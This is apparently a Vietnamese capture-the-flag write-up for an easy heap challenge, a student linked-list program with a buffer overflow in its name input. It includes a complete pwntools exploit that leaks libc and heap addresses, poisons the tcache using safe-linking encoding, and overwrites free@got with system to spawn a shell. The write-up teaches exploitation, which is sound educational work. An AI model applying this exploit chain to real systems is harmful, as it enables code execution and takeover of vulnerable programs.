# [CTF] - [LAPTRINHCOBAN]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy


---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `chall.c`, `chall` ,`Dockerfile` , `flag` , `libc.so.6`
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Partial RELRO
      Stack:    No Canary found
      NX:       NX enabled
      PIE:      N0 PIE

### 2. Phân tích tĩnh : 
- Chương trình tạo `struct sinhVien ` với các biến :
```
struct sinhVien {
    char *name;
    unsigned int age;
    float score;
    struct sinhVien *next;
};
```
- Sau đó cho chọn các `op` để thêm xóa và in danh sách 
- Các phần tử `sinhVien` được liên kết = liên kết đơn 
- Trong `make SV` có thể thấy được lỗi `bof` , ta nhập `size` là bao nhiêu nhưng khi nhận dữ liệu vào , nó lại cho nhập tới `0x1337` 
```
sinhVien *makeSV() {
    sinhVien *newSV = (sinhVien*)malloc(sizeof(sinhVien));
    unsigned int size ;
    printf("Size name: ");
    scanf("%u",&size) ;
    newSV->name = malloc(size);
    printf("Name: ");
    my_read(newSV->name,0x1337) ;   // bof
    printf("Age: ");
    scanf("%u", &newSV->age);
    printf("Score: ");
    scanf("%f", &newSV->score);
    getchar();
    newSV->next = NULL;
    return newSV;
}
```

## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
- Đầu tiên ta đã biết mọi lớp bảo về hầu như đã tắt chỉ còn mỗi `NX` bật , có thể tấn công `GOT` lẫn `ROP` 
- Vì để thuận tiện cho khai thác ta sẽ `leak` mọi thứ nhiều nhất có thể 
- Ta sẽ làm gì với `BOF` ở trên chứ ? Đúng vậy ta sẽ `leak libc` từ đó . Khi chương trình thêm 1 SV mới nó sẽ `malloc` 2 lần ,` 0x18byte` cho  `struct` chứa : 
![alt text](image.png)
- Địa chỉ bắt đầu từ `0x1b8a1290` với ngay sau dưới là con trỏ của `name` , `name` nằm ngay dưới sau khi hết `SV` .
- Ta đều đã biết trước khi cấp phát 1 vùng nhớ `heap` với chương trình sẽ tìm kiếm xem các `bin` trước , nếu có vùng có kích thước hợp lệ sẽ dùng nó trước . Trong bài nay ta sẽ dùng cơ chế đó để có thể `leak libc` 
- Ta để ý thấy trong hàm in SV nó in kiểu `scanf %s` từ `SV -> Name` , ta chỉ cần ghì đè dữ liệu của `SV -> Name` thành địa chỉ `GOT` bất kì để chương trình in ra địa chỉ `libc` bên trong , từ đó `leak` được `libc` cách dễ dàng .
- Ta tạo 2 SV rồi `free` hết , sau đó tạo lại 1 `chunk` cùng kích thước , sau đó tận dụng `BOF` ở `Name` để có thể `ovr địa chỉ của `Name` ở phía dưới :
```

## tao 0 
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'20')
p.sendafter(b'Name: ',b'A' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

## tao 1
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'20')
p.sendafter(b'Name: ',b'B' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

## xoa 0 
p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'0')

## tao lai 0 de leak
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'20')
payload = b'A' * 0x18 + p64(0x21) + p64(0x404020)
p.sendafter(b'Name: ',payload)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

## leak
p.sendlineafter(b'> ',b'2')
p.recvuntil(b'NAME: ')
libc_leak = u64(p.recv(6).ljust(8,b'\x00'))
libc.address = libc_leak - 0x80e50
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}')
```

- Sau khi `leak libc` mấy bài `write-up` khác tôi đã đọc qua thấy toàn `fake file` , kĩ thuật đó khá khó hiểu , tôi thực sự không thể hiểu được , nên tôi nghĩ 1 cách khác 
- Vì bài này có thể tấn công `GOT` nên tôi đã làm theo hướng đó . Để ý thấy :
```
    free(temp->name);
    free(temp);
```
- Dự định của ta sẽ là đổi `free` thành `system` , với `Name` sẽ là `/bin/sh\x00` , khi chạy thành công sẽ là :
```
system(/bin/sh)
```
- Để làm được điều đó thứ ta cần là `heap base` , nếu tôi không nhầm thì theo cơ chế khi có 1 `chunks` thuộc `unsortbin` , chương trình mà yêu cầu cấp `1 chunks` bé hơn về kích thước , nó sẽ xé dữ liệu ra và trong mảng đó có cả địa chỉ của `heap` , ta chỉ việc dùng bài cũ để có thể leak nó ra , nhưng khác là sẽ kiểu nhập chuỗi để nó in 1 cục dính với `Name` :
```
## tao 2 va 3 
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'2000')
p.sendafter(b'Name: ',b'C' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'100')
p.sendafter(b'Name: ',b'D' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

## xoa 2 
p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'2')

## tao 2
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
p.sendafter(b'Name: ',b'C'* 16)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'2')
## leak heap
p.recvuntil(b'C' * 16)
heap_leak = u64(p.recv(4).ljust(8,b'\x00'))
heap_adr = heap_leak - 0x330
log.info(f'heap leak : {hex(heap_leak)}')
log.info(f'heap adr : {hex(heap_adr)}')
```
- Tiếp theo ta phải hiểu cách lưu quản lý dữ liệu trong `Tcache` :
- Các `chunk` trong đó được nối với nhau bằng liên kết đơn giống hệt các SV nối với nhau với cơ chế `LIFO` , ví dụ 3 `chunk` trong đó sẽ kiểu :
```
A -> B -> C -> NULL
```
- Mỗi `chunk` khi vô đây đều có 2 phần trong phần `data` là `*next` chứa địa chỉ đã được mã hóa , nó trỏ đến `chunk` kế và `key` dùng để chống `double free` 
- Điều ta mong muốn là có thể chèn 1 địa chỉ mong muốn vào đó , cho chương trình thay vì nhảy vào `chunks` mới tạo sẽ nhảy vào nơi khác :
```
A -> B -> X 
```
- Áp dụng điều đó vào bài , ta khởi tạo 3 SV y như ví dụ sau đó `free` hết chúng ,nó trông như này :

![alt text](image-1.png)

- Vì mỗi lần tạo `SV` sẽ có 2 chunks gắn liền nhau , vậy nên trong `Tcache` sẽ là :

![alt text](image-2.png)

- 3 chunk của `SV` , 3 chunk của `Name` , thứ ta muốn ghì đè ở đây là '*next B -> Name` vì thay vì đến C->Name sẽ đến `free@got - 8` vì nếu kiểm tra thấy nó không chia hết cho 16 , khả năng không hợp lệ . 
- Sau khi `free` ta tạo A sau đó ghì đè đến `*next B -> Name` , trước khi đến đó phải qua `*next B -> struct` , Nếu ta làm mấy giá trị ban đầu mọi thứ sẽ thành không , Sau khi biết được cách mã hóa của nó , tôi làm y như vậy để có thể ghi đè qua như cách ta thoát khỏi `canary` : 
```
encode = địa chỉ đích ^ (địa chỉ của chunk ghi >> 12)
```
- Từ đó qua được và ghi theo công thức y như vậy đối với  `*next B -> Name` thay địa chỉ đích = `free&got - 8`
- Sau đó ta tạo B như thường , đến C thì Name nó nhảy vô 8 byte đầu tiên ghi `/bin/sh` = `free&got - 8`  sau đó `free&got = system` ==> chạy `free(C)` sẽ nổ shell 
```
target = 0x404010
pos = heap_adr + 0x3c0

## tao 4 5 6

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
p.sendafter(b'Name: ',b'E' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
p.sendafter(b'Name: ',b'F' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
p.sendafter(b'Name: ',b'G' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'2')

## xoa 6 5 4
p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'6')
p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'5')
p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'4')

#tao 4
p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
payload = b'A' *0x28 + p64(0x21) + p64((heap_adr + 0x410 )^(pos >> 12))
payload += b'A' * 0x10 + p64(0x31) + p64((target)^(pos >> 12))
p.sendafter(b'Name: ',payload)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
p.sendafter(b'Name: ',b'G' * 8)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'1')
p.sendlineafter(b'name: ',b'30')
payload = b'/bin/sh\x00' + p64(libc.sym['system'])
p.sendafter(b'Name: ',payload)
p.sendlineafter(b'Age: ',b'2')
p.sendlineafter(b'Score: ',b'2')

p.sendlineafter(b'> ',b'3')
p.sendlineafter(b'Index: ',b'6')

p.interactive()
```